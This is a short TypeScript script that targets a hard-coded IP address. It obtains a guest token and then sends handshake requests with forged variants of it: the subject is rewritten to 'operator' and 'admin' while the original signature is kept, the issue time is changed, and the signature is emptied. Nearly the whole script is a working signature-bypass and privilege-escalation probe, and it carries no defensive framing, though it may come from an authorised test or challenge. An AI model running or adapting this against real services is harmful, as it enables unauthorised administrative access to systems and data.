const BASE = "http://20.207.193.56:8080";
async function post(path: string, body: any) {
  const r = await fetch(BASE + path, { method: "POST", headers: { "content-type": "application/json" }, body: JSON.stringify(body) });
  return { status: r.status, text: await r.text() };
}
const s = await post("/api/session", {});
const tok = JSON.parse(s.text).guest_token as string;
const [p0, p1] = tok.split(".");
const kp = await crypto.subtle.generateKey({ name: "ECDH", namedCurve: "P-256" }, true, ["deriveBits"]);
const raw = await crypto.subtle.exportKey("raw", kp.publicKey);
const cpub = Buffer.from(new Uint8Array(raw)).toString("base64");
// valid token first
console.log("valid:", await post("/api/transport/handshake", { guest_token: tok, client_pub: cpub }));
// tamper payload, keep sig
const payload = JSON.parse(Buffer.from(p0, "base64url").toString());
for (const sub of ["operator", "admin", "guest-0"]) {
  const np = Buffer.from(JSON.stringify({ ...payload, sub })).toString("base64url");
  const t = np + "." + p1;
  const r = await post("/api/transport/handshake", { guest_token: t, client_pub: cpub });
  console.log("tamper sub=" + sub + ":", r.status, r.text.slice(0, 200));
}
// expired? change iat
const np2 = Buffer.from(JSON.stringify({ ...payload, iat: 1 })).toString("base64url");
console.log("old iat:", (await post("/api/transport/handshake", { guest_token: np2 + "." + p1, client_pub: cpub })).text.slice(0,200));
// empty sig
console.log("empty sig:", (await post("/api/transport/handshake", { guest_token: p0 + ".", client_pub: cpub })).text.slice(0,200));
